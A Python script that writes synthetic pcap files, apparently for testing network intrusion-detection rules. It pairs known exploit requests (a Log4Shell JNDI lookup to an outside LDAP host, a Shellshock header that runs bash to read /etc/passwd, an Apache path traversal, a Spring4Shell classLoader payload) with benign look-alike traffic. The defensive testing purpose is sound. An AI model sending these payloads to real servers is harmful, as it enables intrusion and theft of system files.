#!/usr/bin/env python3
"""Write the synthetic pcaps used by findings.json.

    gen_test_pcaps.py <outdir>

Each attack pcap holds one HTTP request carrying a well-known exploit
pattern, from 203.0.113.5 (external) to 10.0.0.2:80 (HOME_NET). The benign
pcap holds look-alike but harmless requests to the same server, so that a
rule which is too broad fails the benign check.
"""
import os
import random
import struct
import sys

random.seed(5)
CLIENT, SERVER = '203.0.113.5', '10.0.0.2'


def csum(b):
    if len(b) % 2:
        b += b'\0'
    s = sum(struct.unpack('!%dH' % (len(b) // 2), b))
    s = (s >> 16) + (s & 0xffff)
    s += s >> 16
    return ~s & 0xffff


def ip(a):
    return bytes(int(x) for x in a.split('.'))


def tcp(src, dst, sp, dp, seq, ack, flags, payload=b''):
    t = struct.pack('!HHIIBBHHH', sp, dp, seq, ack, 5 << 4, flags, 65535, 0, 0) + payload
    c = csum(ip(src) + ip(dst) + struct.pack('!BBH', 0, 6, len(t)) + t)
    t = t[:16] + struct.pack('!H', c) + t[18:]
    h = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(t), random.randint(0, 65535), 0, 64, 6, 0,
                    ip(src), ip(dst))
    h = h[:10] + struct.pack('!H', csum(h)) + h[12:]
    return b'\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\x08\x00' + h + t


def http_session(t, sport, request, status=b'200 OK', body=b'<html>ok</html>'):
    c, s, dp = CLIENT, SERVER, 80
    resp = b'HTTP/1.1 ' + status + b'\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n' % len(body) + body
    a, b = 1000, 5000
    S, A, P, F = 2, 16, 8, 1
    pk = [(0, c, s, sport, dp, a, 0, S, b''), (0.001, s, c, dp, sport, b, a + 1, S | A, b''),
          (0.002, c, s, sport, dp, a + 1, b + 1, A, b''), (0.003, c, s, sport, dp, a + 1, b + 1, P | A, request),
          (0.004, s, c, dp, sport, b + 1, a + 1 + len(request), P | A, resp),
          (0.005, c, s, sport, dp, a + 1 + len(request), b + 1 + len(resp), F | A, b''),
          (0.006, s, c, dp, sport, b + 1 + len(resp), a + 2 + len(request), F | A, b''),
          (0.007, c, s, sport, dp, a + 2 + len(request), b + 2 + len(resp), A, b'')]
    return [(t + d, tcp(*p)) for d, *p in pk]


def get(path, headers=()):
    h = [b'GET ' + path + b' HTTP/1.1', b'Host: shop.example.org'] + list(headers)
    return b'\r\n'.join(h) + b'\r\n\r\n'


def post(path, body, headers=()):
    h = [b'POST ' + path + b' HTTP/1.1', b'Host: shop.example.org',
         b'Content-Type: application/x-www-form-urlencoded', b'Content-Length: %d' % len(body)] + list(headers)
    return b'\r\n'.join(h) + b'\r\n\r\n' + body


UA = b'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0'

ATTACKS = {
    'log4shell': get(b'/search?q=shoes', [b'User-Agent: ${jndi:ldap://203.0.113.9:1389/Exploit}', b'Accept: */*']),
    'shellshock': get(b'/cgi-bin/status', [b"User-Agent: () { :; }; /bin/bash -c 'cat /etc/passwd'", b'Accept: */*']),
    'apache-traversal': get(b'/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd', [UA]),
    'spring4shell': post(b'/app/register',
                         b'class.module.classLoader.resources.context.parent.pipeline.first.pattern='
                         b'%25%7Bc2%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp',
                         [UA]),
}

BENIGN = [
    get(b'/search?q=shoes', [UA, b'Accept: text/html']),
    get(b'/cgi-bin/status', [UA]),
    get(b'/static/app.js?v=%2e1', [UA]),
    get(b'/docs/a%2fb/index.html', [UA]),
    get(b'/api/items?filter=%7B%22color%22%3A%22red%22%7D', [UA, b'Accept: application/json']),
    post(b'/app/register', b'name=alice&email=alice%40example.org&class=premium&module=checkout', [UA]),
    post(b'/app/login', b'username=bob&password=hunter2', [UA]),
    get(b'/', [b'User-Agent: curl/8.10.1', b'Accept: */*']),
]


def write(path, pkts):
    pkts.sort(key=lambda x: x[0])
    with open(path, 'wb') as f:
        f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
        for t, d in pkts:
            us = int(round((t % 1) * 1e6))
            f.write(struct.pack('<IIII', int(t) + us // 1000000, us % 1000000, len(d), len(d)) + d)


def main():
    out = sys.argv[1]
    os.makedirs(out, exist_ok=True)
    T0 = 1700000000.0
    for name, req in ATTACKS.items():
        write(os.path.join(out, name + '.pcap'), http_session(T0, 40000, req))
    pk = []
    for i, req in enumerate(BENIGN):
        pk += http_session(T0 + i, 41000 + i, req)
    write(os.path.join(out, 'benign-http.pcap'), pk)
    print('wrote', len(ATTACKS), 'attack pcaps and benign-http.pcap to', out)


if __name__ == '__main__':
    main()
